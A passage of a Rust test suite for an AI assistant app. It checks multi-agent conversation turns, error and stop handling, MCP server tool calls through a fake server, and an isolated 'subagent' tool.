        assert_eq!(b.nb_requetes(), 1);
        assert_eq!(v["entrees"][1]["texte"], "seul");
        assert_eq!(v["entrees"][1]["auteur"], "relecteur");
        assert!(b.requete(0).contains("Your name is Relecteur"));
        assert!(!b.requete(0).contains("and with the agents"));
    }

    #[tokio::test]
    async fn REQ067_AC7_arreter_pendant_le_premier_le_second_ne_repond_pas() {
        let b = banc("m-ac7", true, None).await;
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        let mut lente = texte("trop tard", 1);
        lente.2 = 30_000;
        b.scenario(vec![lente]);
        let id = b.envoyer_a(None, &[rel, tes], "go").unwrap();
        b.attendre(&id, |v| b.nb_requetes() == 1 && v["actif"] == "relecteur")
            .await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["enCours"], false);
        assert_eq!(v["actif"], Value::Null);
        assert_eq!(
            v["entrees"][1],
            json!({"type": "fin", "texte": "Arrêté.", "auteur": "relecteur"})
        );
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(b.nb_requetes(), 1);
        // le message suivant fait répondre les deux
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        b.envoyer_a(Some(&id), &[], "deux").unwrap();
        let v = b
            .attendre(&id, |v| v["total"] == 5 && v["enCours"] == false)
            .await;
        assert_eq!(v["entrees"][3]["auteur"], "relecteur");
        assert_eq!(v["entrees"][4]["auteur"], "testeur");
    }

    #[tokio::test]
    async fn REQ067_AC8_erreur_du_premier_finit_le_tour() {
        let b = banc("m-ac8", true, None).await;
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        b.scenario(vec![(429, json!({"error": "trop"}), 0), texte("jamais", 1)]);
        let id = b.envoyer_a(None, &[rel, tes], "go").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 2, "{e:?}");
        assert_eq!(e[1]["type"], "message");
        assert_eq!(e[1]["variante"], "erreur");
        assert_eq!(e[1]["texte"], "OpenAI a refusé la requête (429).");
        assert_eq!(v["actif"], Value::Null);
        tokio::time::sleep(Duration::from_millis(200)).await;
        assert_eq!(b.nb_requetes(), 1);
        // on peut renvoyer un message
        b.envoyer_a(Some(&id), &[], "encore").unwrap();
        b.fini(&id).await;
    }

    #[tokio::test]
    async fn REQ067_AC9_sans_cle_pour_le_second_aucune_requete() {
        let b = banc("m-ac9", true, None).await;
        b.reglages
            .enregistrer_profil(&json!({"nom": "an", "provider": "anthropic", "modele": "c"}))
            .unwrap();
        let an = b.reglages.vue()["profils"]
            .as_array()
            .unwrap()
            .iter()
            .find(|p| p["nom"] == "an")
            .unwrap()["id"]
            .as_str()
            .unwrap()
            .to_string();
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", Some(&an));
        let r = b.envoyer_a(None, &[rel, tes], "go").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "sans-cle",
                provider: Some("Anthropic")
            })
        );
        assert_eq!(b.nb_requetes(), 0);
        assert!(!b.dir.join(".yaide").join("conversations").exists());
    }

    #[tokio::test]
    async fn REQ067_AC11_copie_prise_au_premier_message() {
        let b = banc("m-ac11", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("a", 1), texte("b", 1), texte("c", 1)]);
        let id = b.envoyer_a(None, std::slice::from_ref(&rel), "un").unwrap();
        b.fini(&id).await;
        let modifie = Agent {
            couleur: "rose".into(),
            nom: "Autre".into(),
            ..rel
        };
        b.envoyer_a(Some(&id), std::slice::from_ref(&modifie), "deux")
            .unwrap();
        let v = b
            .attendre(&id, |v| v["total"] == 4 && v["enCours"] == false)
            .await;
        assert_eq!(v["agents"][0]["couleur"], "violet");
        assert_eq!(v["agents"][0]["nom"], "Relecteur");
        assert_eq!(v["agents"].as_array().unwrap().len(), 1);
        let neuve = b.envoyer_a(None, &[modifie], "trois").unwrap();
        let v = b.fini(&neuve).await;
        assert_eq!(v["agents"][0]["couleur"], "rose");
    }

    #[tokio::test]
    async fn REQ067_profil_supprime_prend_le_defaut() {
        let b = banc("m-supp", true, None).await;
        let p2 = b.profil2();
        let rel = b.agent("Relecteur", Some(&p2));
        b.reglages.supprimer_profil(&p2).unwrap();
        b.scenario(vec![texte("ok", 1)]);
        let id = b.envoyer_a(None, &[rel], "go").unwrap();
        b.fini(&id).await;
        assert_eq!(b.corps(0)["model"], "m");
        // aucun profil : refus
        b.reglages.supprimer_profil(&b.profil).unwrap();
        let rel = b.agent("Testeur", None);
        let r = b.envoyer_a(None, &[rel], "go").unwrap_err();
        assert_eq!(
            r,
            ErreurEnvoi::Refus(Refus {
                motif: "sans-profil",
                provider: None
            })
        );
    }

    #[test]
    fn messages_pour_reunit_les_messages_utilisateur() {
        let u = |t: &str| Entree::Utilisateur { texte: t.into() };
        let a = |t: &str, d: &str| Entree::Agent {
            texte: t.into(),
            auteur: Some(d.into()),
            raisonnement: String::new(),
            blocs: Vec::new(),
        };
        let entrees = vec![u("un"), u("deux"), a("rep", "a"), a("", "a"), u("trois")];
        let noms = vec![("a".to_string(), "Alice".to_string())];
        let m = messages_pour(&entrees, Some("b"), &noms, &[]);
        assert_eq!(m.len(), 1);
        assert!(
            matches!(&m[0], Message::Utilisateur(t) if t == "un\n\ndeux\n\n[Alice] rep\n\ntrois")
        );
        // sans agent : rien n'est réuni
        let sans = messages(&[u("a"), u("b")]);
        assert_eq!(sans.len(), 2);
        // pour Alice : ses réponses restent les siennes
        // (une réponse vide ne donne plus de message vide)
        let m = messages_pour(&entrees, Some("a"), &noms, &[]);
        assert_eq!(m.len(), 3);
    }

    #[test]
    fn titre_premiere_ligne_coupee_a_50() {
        assert_eq!(titre("bonjour\nsuite"), "bonjour");
        assert_eq!(titre("\n  salut  \nx"), "salut");
        let cinquante = "é".repeat(50);
        assert_eq!(titre(&cinquante), cinquante);
        assert_eq!(titre(&format!("{cinquante}x")), format!("{cinquante}…"));
    }

    #[test]
    fn REQ085_AC7_les_blocs_et_le_raisonnement_d_un_autre_agent_ne_partent_pas() {
        let bloc = json!({"type": "thinking", "thinking": "secret", "signature": "s"});
        let entrees = vec![
            Entree::Utilisateur { texte: "q".into() },
            Entree::Agent {
                texte: "avis".into(),
                auteur: Some("r".into()),
                raisonnement: "secret".into(),
                blocs: vec![bloc.clone()],
            },
        ];
        let noms = vec![("r".to_string(), "Relecteur".to_string())];
        let pour_testeur = messages_pour(&entrees, Some("t"), &noms, &[]);
        assert_eq!(pour_testeur.len(), 1);
        assert!(
            matches!(&pour_testeur[0], Message::Utilisateur(t) if t == "q\n\n[Relecteur] avis")
        );
        let pour_relecteur = messages_pour(&entrees, Some("r"), &noms, &[]);
        assert!(matches!(&pour_relecteur[1],
            Message::Agent { blocs, .. } if *blocs == vec![bloc]));
    }

    #[test]
    fn REQ085_AC6_entree_agent_ancienne_se_lit_et_s_ecrit_comme_avant() {
        let e: Entree = serde_json::from_str(r#"{"type":"agent","texte":"salut"}"#).unwrap();
        assert_eq!(
            e,
            Entree::Agent {
                texte: "salut".into(),
                auteur: None,
                raisonnement: String::new(),
                blocs: Vec::new()
            }
        );
        assert_eq!(
            serde_json::to_value(&e).unwrap(),
            json!({"type": "agent", "texte": "salut"})
        );
    }

    #[test]
    fn REQ258_AC5_AC7_ligne_d_invocation_selon_le_premier_mot() {
        let ligne = "The user invokes your skill revue-pr: read .yaide/agents/r/skills/revue-pr/SKILL.md and follow it for this message.";
        let skills = vec!["revue-pr".to_string()];
        let texte_pour = |t: &str, moi: Option<&str>, sk: &[String]| {
            let e = vec![Entree::Utilisateur { texte: t.into() }];
            match messages_pour(&e, moi, &[], sk).remove(0) {
                Message::Utilisateur(x) => x,
                _ => panic!("message attendu"),
            }
        };
        for t in ["/inconnu x", "voir /revue-pr", " /revue-pr", "/revue-prx"] {
            assert_eq!(texte_pour(t, Some("r"), &skills), t, "{t}");
        }
        assert_eq!(
            texte_pour("/revue-pr", Some("r"), &skills),
            format!("/revue-pr\n\n{ligne}")
        );
        assert_eq!(
            texte_pour("/revue-pr HEAD~1", Some("r"), &skills),
            format!("/revue-pr HEAD~1\n\n{ligne}")
        );
        // Sans agent : tel quel.
        assert_eq!(texte_pour("/revue-pr", None, &[]), "/revue-pr");
        // Agent sans ce skill : tel quel.
        assert_eq!(texte_pour("/revue-pr", Some("t"), &[]), "/revue-pr");
    }

    #[test]
    fn REQ085_AC6_une_entree_avec_seulement_du_raisonnement_ne_donne_aucun_message() {
        let entrees = vec![
            Entree::Utilisateur { texte: "q".into() },
            Entree::Agent {
                texte: String::new(),
                auteur: None,
                raisonnement: "je pense".into(),
                blocs: Vec::new(),
            },
        ];
        let m = messages_pour(&entrees, None, &[], &[]);
        assert_eq!(m.len(), 1);
        assert!(matches!(&m[0], Message::Utilisateur(_)));
    }

    // --- serveurs MCP (REQ-095) ---

    fn faux_mcp() -> String {
        Path::new(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("tests/faux-mcp.mjs")
            .display()
            .to_string()
    }

    impl Banc {
        /// `mcp.json` de l'utilisateur avec ces serveurs : (nom, options du faux serveur).
        fn mcp(&self, serveurs: &[(&str, Vec<String>)]) {
            let corps: Vec<String> = serveurs
                .iter()
                .map(|(n, o)| {
                    let mut args = vec![faux_mcp()];
                    args.extend(o.iter().cloned());
                    format!("{}:{}", json!(n), json!({"command": "node", "args": args}))
                })
                .collect();
            // Un `.yaide/mcp.json` du projet, sans effet : seul le fichier de l'utilisateur compte.
            std::fs::create_dir_all(self.dir.join(".yaide")).unwrap();
            std::fs::write(
                self.dir.join(".yaide/mcp.json"),
                r#"{"mcpServers":{"projet":{"command":"node","args":[]}}}"#,
            )
            .unwrap();
            let fichier = self.reglages.dossier().join("mcp.json");
            std::fs::create_dir_all(self.reglages.dossier()).unwrap();
            std::fs::write(
                fichier,
                format!("{{\"mcpServers\":{{{}}}}}", corps.join(",")),
            )
            .unwrap();
        }
    }

    fn noms_outils(corps: &Value) -> Vec<String> {
        corps["tools"]
            .as_array()
            .unwrap()
            .iter()
            .map(|t| t["function"]["name"].as_str().unwrap().to_string())
            .collect()
    }

    #[tokio::test]
    async fn REQ097_AC1_REQ098_AC1_list_agents_et_save_agent_offerts_avec_ou_sans_agent() {
        let b = banc("a097-ac1", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        let id2 = b
            .envoyer_a(None, std::slice::from_ref(&rel), "deux")
            .unwrap();
        b.fini(&id2).await;
        for i in 0..2 {
            let corps: Value = serde_json::from_str(&b.requete(i)).unwrap();
            let noms = noms_outils(&corps);
            let attendus: Vec<String> = outils::definitions().into_iter().map(|d| d.nom).collect();
            assert_eq!(noms, attendus, "requête {i}");
            for n in [
                "list_agents",
                "list_agent_templates",
                "save_agent",
                "get_config",
                "save_provider",
                "save_profile",
                "save_mcp_server",
                "save_interface",
            ] {
                let t = corps["tools"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .find(|t| t["function"]["name"] == n)
                    .unwrap_or_else(|| panic!("{n} absent de la requête {i}"));
                assert!(!t["function"]["description"].as_str().unwrap().is_empty());
                assert_eq!(t["function"]["parameters"]["type"], "object");
                let props = t["function"]["parameters"]["properties"]
                    .as_object()
                    .unwrap();
                assert!(!props.contains_key("key") && !props.contains_key("api_key"));
                if n == "save_agent" {
                    assert_eq!(props["template"]["type"], "string", "requête {i}");
                }
            }
        }
    }

    #[tokio::test]
    async fn REQ095_AC1_AC2_outil_mcp_offert_appele_et_journalise() {
        let b = banc("mcp-ac1", true, None).await;
        b.mcp(&[("echo", vec![])]);
        b.scenario(vec![
            appels(&[("m1", "mcp__echo__dire", json!({"texte": "bonjour"}))]),
            texte("fini", 3),
        ]);
        let id = b.envoyer(None, "dis").unwrap();
        let v = b.fini(&id).await;
        // AC-095-1
        let outils = noms_outils(&serde_json::from_str(&b.requete(0)).unwrap());
        let mut attendus: Vec<String> = outils::definitions().into_iter().map(|d| d.nom).collect();
        attendus.push("mcp__echo__dire".into());
        assert_eq!(outils, attendus);
        let corps: Value = serde_json::from_str(&b.requete(0)).unwrap();
        let def = corps["tools"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| t["function"]["name"] == "mcp__echo__dire")
            .unwrap();
        assert_eq!(def["function"]["description"], "Outil dire du faux serveur");
        assert_eq!(
            def["function"]["parameters"]["properties"]["texte"]["type"],
            "string"
        );
        // AC-095-2
        assert!(b.requete(1).contains("dit: bonjour"));
        assert_eq!(b.nb_requetes(), 2);
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 4, "{e:?}");
        assert_eq!(e[2]["nom"], "mcp__echo__dire");
        assert_eq!(e[2]["serveur"], "echo");
        assert_eq!(e[2]["outil"], "dire");
        assert_eq!(e[2]["argument"], "{\"texte\":\"bonjour\"}");
        assert_eq!(e[2]["etat"], "reussi");
        assert_eq!(e[2]["resultat"], "dit: bonjour");
        assert_eq!(e[3]["texte"], "fini");
    }

    #[tokio::test]
    async fn REQ095_AC6_AC14_problemes_en_alertes_apres_le_message_a_chaque_tour() {
        let b = banc("mcp-ac6", true, None).await;
        std::fs::create_dir_all(b.reglages.dossier()).unwrap();
        std::fs::write(
            b.reglages.dossier().join("mcp.json"),
            r#"{"mcpServers":{"un":{"url":"https://a.example/mcp"},"deux":{"args":[]},"ok":{"command":"node","args":["FAUX"]}}}"#
                .replace("FAUX", &faux_mcp()),
        )
        .unwrap();
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e[0]["type"], "utilisateur");
        assert_eq!(e[1]["type"], "message");
        assert_eq!(e[1]["variante"], "alerte");
        assert!(e[1]["texte"]
            .as_str()
            .unwrap()
            .contains("Le serveur MCP un n'a pas démarré"));
        assert_eq!(e[2]["variante"], "alerte");
        assert!(e[2]["texte"]
            .as_str()
            .unwrap()
            .contains("Le serveur MCP deux n'a pas démarré"));
        assert_eq!(e[3]["type"], "agent");
        // le tour continue avec les outils de REQ-057 et celui du serveur sain
        let outils = noms_outils(&serde_json::from_str(&b.requete(0)).unwrap());
        assert!(outils.contains(&"read".to_string()) && outils.contains(&"mcp__ok__dire".into()));
        // les problèmes reviennent au tour suivant
        b.envoyer(Some(&id), "deux").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 8, "{e:?}");
        assert_eq!(e[5]["variante"], "alerte");
        assert_eq!(e[6]["variante"], "alerte");
        assert_eq!(e[7]["type"], "agent");
        // JSON cassé
        std::fs::write(b.reglages.dossier().join("mcp.json"), "{").unwrap();
        b.scenario(vec![texte("c", 1)]);
        b.envoyer(Some(&id), "trois").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert!(e[9]["texte"].as_str().unwrap().starts_with(&format!(
            "{} est illisible. Corrigez-le pour utiliser ses serveurs.",
            b.reglages.dossier().join("mcp.json").display()
        )));
        assert_ne!(e[9]["detail"], "");
        assert_eq!(e[10]["texte"], "c");
        let outils = noms_outils(&serde_json::from_str(&b.requete(b.nb_requetes() - 1)).unwrap());
        assert_eq!(outils.len(), outils::definitions().len());
    }

    #[tokio::test]
    async fn REQ095_AC9_arreter_pendant_un_appel_puis_le_serveur_repond() {
        let b = banc("mcp-ac9", true, None).await;
        let note = b.dir.join("note.jsonl");
        b.mcp(&[(
            "echo",
            vec!["--delai=1500".into(), format!("--note={}", note.display())],
        )]);
        b.scenario(vec![appels(&[
            ("m1", "mcp__echo__dire", json!({"texte": "x"})),
            ("m0", "mcp__echo__dire", json!({"texte": "y"})),
        ])]);
        let id = b.envoyer(None, "un").unwrap();
        b.attendre(&id, |v| {
            v["entrees"]
                .as_array()
                .unwrap()
                .iter()
                .any(|e| e["type"] == "outil" && e["etat"] == "enCours")
        })
        .await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        let e = v["entrees"].as_array().unwrap();
        let n = e.len();
        assert_eq!(e[n - 3]["id"], "m1");
        assert_eq!(e[n - 3]["etat"], "echec");
        assert_eq!(e[n - 3]["serveur"], "echo");
        assert_eq!(e[n - 2]["id"], "m0");
        assert_eq!(e[n - 2]["resultat"], "Not run: stopped by the user.");
        assert_eq!(e[n - 2]["serveur"], "echo");
        assert_eq!(e[n - 2]["outil"], "dire");
        assert_eq!(e[n - 1], json!({"type": "fin", "texte": "Arrêté."}));
        b.scenario(vec![
            appels(&[("m2", "mcp__echo__dire", json!({"texte": "encore"}))]),
            texte("fini", 1),
        ]);
        b.envoyer(Some(&id), "deux").unwrap();
        let v = b.fini(&id).await;
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e[e.len() - 2]["resultat"], "dit: encore");
        assert_eq!(e[e.len() - 2]["etat"], "reussi");
        // un seul processus pour les deux tours
        assert_eq!(std::fs::read_to_string(&note).unwrap().lines().count(), 1);
    }

    #[tokio::test]
    async fn REQ095_AC10_deux_agents_recoivent_et_appellent_les_outils_mcp() {
        let b = banc("mcp-ac10", true, None).await;
        let rel = b.agent("Relecteur", None);
        let tes = b.agent("Testeur", None);
        b.mcp(&[("echo", vec![]), ("cassé", vec!["--quitter=1".into()])]);
        b.scenario(vec![
            appels(&[("m1", "mcp__echo__dire", json!({"texte": "un"}))]),
            texte("rel", 1),
            appels(&[("m2", "mcp__echo__dire", json!({"texte": "deux"}))]),
            texte("tes", 1),
        ]);
        let id = b.envoyer_a(None, &[rel, tes], "go").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(b.nb_requetes(), 4);
        for i in [0, 2] {
            let outils = noms_outils(&b.corps(i));
            assert!(outils.contains(&"mcp__echo__dire".to_string()), "{i}");
        }
        let e = v["entrees"].as_array().unwrap();
        let alertes = e.iter().filter(|x| x["type"] == "message").count();
        assert_eq!(alertes, 1, "une seule fois par message : {e:?}");
        assert_eq!(e[1]["variante"], "alerte");
        let appels_mcp: Vec<(&Value, &Value)> = e
            .iter()
            .filter(|x| x["type"] == "outil")
            .map(|x| (&x["auteur"], &x["resultat"]))
            .collect();
        assert_eq!(
            appels_mcp,
            vec![
                (&json!("relecteur"), &json!("dit: un")),
                (&json!("testeur"), &json!("dit: deux"))
            ]
        );
    }

    // --- outil subagent (REQ-100) ---

    fn sous(prompt: &str) -> (u16, Value, u64) {
        appels(&[("s1", "subagent", json!({"prompt": prompt}))])
    }

    fn outil_de<'a>(v: &'a Value, nom: &str) -> &'a Value {
        v["entrees"]
            .as_array()
            .unwrap()
            .iter()
            .find(|e| e["type"] == "outil" && e["nom"] == nom)
            .unwrap_or_else(|| panic!("outil {nom} absent : {v}"))
    }

    #[tokio::test]
    async fn REQ100_AC1_subagent_offert_avec_ou_sans_agent() {
        let b = banc("a100-ac1", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        let id2 = b.envoyer_a(None, &[rel], "deux").unwrap();
        b.fini(&id2).await;
        for i in 0..2 {
            let corps = b.corps(i);
            let t = corps["tools"]
                .as_array()
                .unwrap()
                .iter()
                .find(|t| t["function"]["name"] == "subagent")
                .unwrap_or_else(|| panic!("subagent absent de la requête {i}"));
            assert!(t["function"]["description"]
                .as_str()
                .unwrap()
                .contains("temporary subagent"));
            assert_eq!(
                t["function"]["parameters"]["properties"]["prompt"]["type"],
                "string"
            );
            assert_eq!(t["function"]["parameters"]["required"], json!(["prompt"]));
            let attendus: Vec<String> = outils::definitions().into_iter().map(|d| d.nom).collect();
            assert_eq!(noms_outils(&corps), attendus);
        }
    }

    #[tokio::test]
    async fn REQ119_AC1_AC2_descriptions_subagent_et_save_agent() {
        let b = banc("a119-ac1", true, None).await;
        let rel = b.agent("Relecteur", None);
        b.scenario(vec![texte("a", 1), texte("b", 1)]);
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        let id2 = b.envoyer_a(None, &[rel], "deux").unwrap();
        b.fini(&id2).await;
        for i in 0..2 {
            let corps = b.corps(i);
            let desc = |nom: &str| {
                corps["tools"]
                    .as_array()
                    .unwrap()
                    .iter()
                    .find(|t| t["function"]["name"] == nom)
                    .unwrap()["function"]["description"]
                    .as_str()
                    .unwrap()
                    .to_string()
            };
            assert_eq!(desc("subagent"), "Run a temporary subagent. Use it when the user asks to launch, invoke or delegate work to subagents. It starts with an empty context, works alone on the prompt with the same tools as you (except subagent) and returns its final answer. Everything it needs must be in the prompt. Nothing is saved: a subagent is not a custom agent.");
            assert_eq!(desc("save_agent"), "Create a custom agent (without folder; name is required unless template is given) or modify the agent of folder (an omitted argument keeps its value). With template (creation only, an id given by list_agent_templates), the agent takes the name, avatar, color, persona and instructions of the template, and each other argument given replaces them. persona and instructions replace the whole persona and instructions files. Custom agents are permanent: they are saved in the project and listed in the Agents panel. Use this tool only when the user explicitly asks to create or modify a custom agent, never to run a subagent or a task: use subagent for that.");
        }
    }

    #[tokio::test]
    async fn REQ100_AC2_AC4_sous_agent_isole_sans_trace_et_historique_relu() {
        let b = banc("a100-ac2", true, None).await;
        std::fs::write(b.dir.join("README.md"), "contenu-readme-z").unwrap();
        std::fs::write(b.dir.join("AGENTS.md"), "regle-maison").unwrap();
        std::fs::create_dir_all(b.dir.join(".yaide/agents")).unwrap();
        b.scenario(vec![
            sous("cherche-x"),
            appels(&[("r1", "read", json!({"path": "README.md"}))]),
            texte("trouvé-y", 999),
            texte("fin-agent", 20),
            texte("suite", 30),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(b.nb_requetes(), 4);
        // AC-100-2
        let r1 = b.corps(1);
        let m = r1["messages"].as_array().unwrap();
        let non_systeme: Vec<&Value> = m.iter().filter(|x| x["role"] != "system").collect();
        assert_eq!(non_systeme.len(), 1, "{r1}");
        assert_eq!(non_systeme[0]["content"], "cherche-x");
        assert!(b.requete(1).contains("regle-maison"));
        assert!(!b.requete(1).contains("lance"));
        assert!(b.requete(2).contains("contenu-readme-z"));
        let derniere = b.requete(3);
        assert!(derniere.contains("trouvé-y"));
        assert!(!derniere.contains("contenu-readme-z"));
        assert!(!derniere.contains("README.md"));
        // AC-100-4
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e.len(), 4, "{e:?}");
        assert_eq!(e[2]["nom"], "subagent");
        assert_eq!(e[2]["argument"], "cherche-x");
        assert_eq!(e[2]["etat"], "reussi");
        assert_eq!(e[2]["resultat"], "trouvé-y");
        assert_eq!(e[3]["texte"], "fin-agent");
        assert_eq!(v["tokens"], 20);
        let noms: Vec<_> = std::fs::read_dir(b.dir.join(".yaide/conversations"))
            .unwrap()
            .map(|f| f.unwrap().file_name())
            .collect();
        assert_eq!(noms, [std::ffi::OsString::from(format!("{id}.json"))]);
        assert_eq!(
            std::fs::read_dir(b.dir.join(".yaide/agents"))
                .unwrap()
                .count(),
            0
        );
        let neuf = gestionnaire(&b.dir, &b.reglages);
        neuf.envoyer(Some(&id), &b.profil, "encore").unwrap();
        for _ in 0..250 {
            if neuf.lire(&id, 0).unwrap()["enCours"] == false {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let r = b.requete(4);
        assert!(r.contains("trouvé-y") && r.contains("fin-agent") && r.contains("encore"));
        assert!(!r.contains("contenu-readme-z"));
    }

    #[tokio::test]
    async fn REQ100_AC3_outils_mcp_sans_subagent_et_modele_du_profil_de_l_agent() {
        let b = banc("a100-ac3", true, None).await;
        b.mcp(&[("echo", vec![])]);
        let p2 = b.profil2();
        let rel = b.agent("Relecteur", Some(&p2));
        b.scenario(vec![
            sous("a"),
            texte("r1", 1),
            texte("fin", 1),
            sous("b"),
            texte("r2", 1),
            texte("fin", 1),
        ]);
        let id = b.envoyer(None, "un").unwrap();
        b.fini(&id).await;
        let id2 = b.envoyer_a(None, &[rel], "deux").unwrap();
        b.fini(&id2).await;
        assert_eq!(b.nb_requetes(), 6);
        for (agent, sub, modele) in [(0, 1, "m"), (3, 4, "m2")] {
            let tous = noms_outils(&b.corps(agent));
            assert!(tous.contains(&"subagent".to_string()));
            let attendus: Vec<String> = tous.into_iter().filter(|n| n != "subagent").collect();
            let corps = b.corps(sub);
            assert_eq!(noms_outils(&corps), attendus);
            assert!(attendus.contains(&"mcp__echo__dire".to_string()));
            assert_eq!(corps["model"], modele);
            assert_eq!(b.corps(agent)["model"], modele);
        }
    }

    #[tokio::test]
    async fn REQ100_AC5_refus_du_provider_et_contexte_plein_arretent_le_sous_agent() {
        let b = banc("a100-ac5", true, Some(100)).await;
        std::fs::write(b.dir.join("README.md"), "x").unwrap();
        b.scenario(vec![
            sous("un"),
            (429, json!({"error": "trop-de-requetes"}), 0),
            texte("agent-continue", 10),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        let o = outil_de(&v, "subagent");
        assert_eq!(o["etat"], "echec");
        let r = o["resultat"].as_str().unwrap();
        assert!(
            r.starts_with("The subagent stopped: OpenAI refused the request (429).")
                && r.contains("trop-de-requetes"),
            "{r}"
        );
        assert!(v["entrees"]
            .as_array()
            .unwrap()
            .iter()
            .all(|e| e["type"] != "message"));
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap()["texte"],
            "agent-continue"
        );
        assert!(b.requete(2).contains("The subagent stopped"));

        let c = banc("a100-ac5b", true, Some(100)).await;
        c.scenario(vec![
            sous("deux"),
            appels(&[("r1", "read", json!({"path": "README.md"}))]),
            texte("agent-continue", 10),
        ]);
        // 100 tokens atteignent la fenêtre : la requête de l'agent (10) ne la touche pas.
        c.script.lock().unwrap().get_mut(1).unwrap().1["usage"]["prompt_tokens"] = json!(100);
        let id = c.envoyer(None, "lance").unwrap();
        let v = c.fini(&id).await;
        let o = outil_de(&v, "subagent");
        assert_eq!(o["etat"], "echec");
        assert_eq!(
            o["resultat"],
            "The subagent stopped: its context window is full."
        );
        assert_eq!(c.nb_requetes(), 3);
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap()["texte"],
            "agent-continue"
        );
        assert_eq!(v["tokens"], 10);
    }

    #[tokio::test]
    async fn REQ100_AC6_arreter_pendant_la_requete_ou_bash_du_sous_agent() {
        let b = banc("a100-ac6", true, None).await;
        let mut lente = texte("trop tard", 1);
        lente.2 = 30_000;
        b.scenario(vec![sous("un"), lente]);
        let id = b.envoyer(None, "lance").unwrap();
        b.attendre(&id, |_| b.nb_requetes() == 2).await;
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["enCours"], false);
        assert_eq!(outil_de(&v, "subagent")["etat"], "echec");
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap(),
            &json!({"type": "fin", "texte": "Arrêté."})
        );

        // pendant un bash du sous-agent
        let pid = b.dir.join("pid");
        let cmd = format!("echo $$ > {}; sleep 30", pid.display());
        b.scenario(vec![
            sous("deux"),
            appels(&[("b1", "bash", json!({"command": cmd}))]),
        ]);
        b.envoyer(Some(&id), "encore").unwrap();
        for _ in 0..250 {
            if pid.exists() && std::fs::read_to_string(&pid).is_ok_and(|t| !t.trim().is_empty()) {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        let p: i32 = std::fs::read_to_string(&pid)
            .unwrap()
            .trim()
            .parse()
            .unwrap();
        assert!(std::path::Path::new(&format!("/proc/{p}")).exists());
        assert!(b.g.arreter(&id));
        let v = b.g.lire(&id, 0).unwrap();
        assert_eq!(v["enCours"], false);
        let e = v["entrees"].as_array().unwrap();
        assert_eq!(e[e.len() - 2]["etat"], "echec");
        assert_eq!(e[e.len() - 1]["texte"], "Arrêté.");
        for _ in 0..100 {
            if !std::path::Path::new(&format!("/proc/{p}")).exists() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
        assert!(!std::path::Path::new(&format!("/proc/{p}")).exists());

        // on peut continuer
        b.scenario(vec![texte("repris", 1)]);
        b.envoyer(Some(&id), "troisieme").unwrap();
        let v = b.fini(&id).await;
        assert_eq!(
            v["entrees"].as_array().unwrap().last().unwrap()["texte"],
            "repris"
        );
    }

    #[tokio::test]
    async fn REQ100_AC7_consigne_absente_echec_sans_requete_du_sous_agent() {
        let b = banc("a100-ac7", true, None).await;
        b.scenario(vec![
            appels(&[("s1", "subagent", json!({}))]),
            texte("fini", 1),
        ]);
        let id = b.envoyer(None, "lance").unwrap();
        let v = b.fini(&id).await;
        let o = outil_de(&v, "subagent");
        assert_eq!(o["etat"], "echec");
        assert_eq!(o["resultat"], "Missing or invalid argument: prompt.");
        assert_eq!(b.nb_requetes(), 2);
    }

    fn appel_avec_texte(texte: &str, id: &str, nom: &str, a: Value) -> (u16, Value, u64) {
        (
            200,
            json!({"choices": [{"message": {"content": texte, "tool_calls": [
                {"id": id, "type": "function",
                 "function": {"name": nom, "arguments": a.to_string()}}]}}],
                   "usage": {"prompt_tokens": 5, "completion_tokens": 1}}),
            0,
        )
    }

    fn types(etapes: &Value) -> Vec<String> {
        etapes
            .as_array()
            .unwrap()
            .iter()
            .map(|e| e["type"].as_str().unwrap().to_string())
            .collect()
    }

    #[tokio::test]
    async fn REQ100_AC4_etapes_gardees_relues_et_jamais_envoyees() {
        let b = banc("a100-ac4e", true, None).await;
        std::fs::write(b.dir.join("README.md"), "contenu-readme-z").unwrap();
        b.scenario(vec![
            sous("cherche-x"),
            appel_avec_texte("je-lis", "r1", "read", json!({"path": "README.md"})),
            texte("trouvé-y", 999),
            texte("fin-agent", 20),
            texte("suite", 30),
        ]);
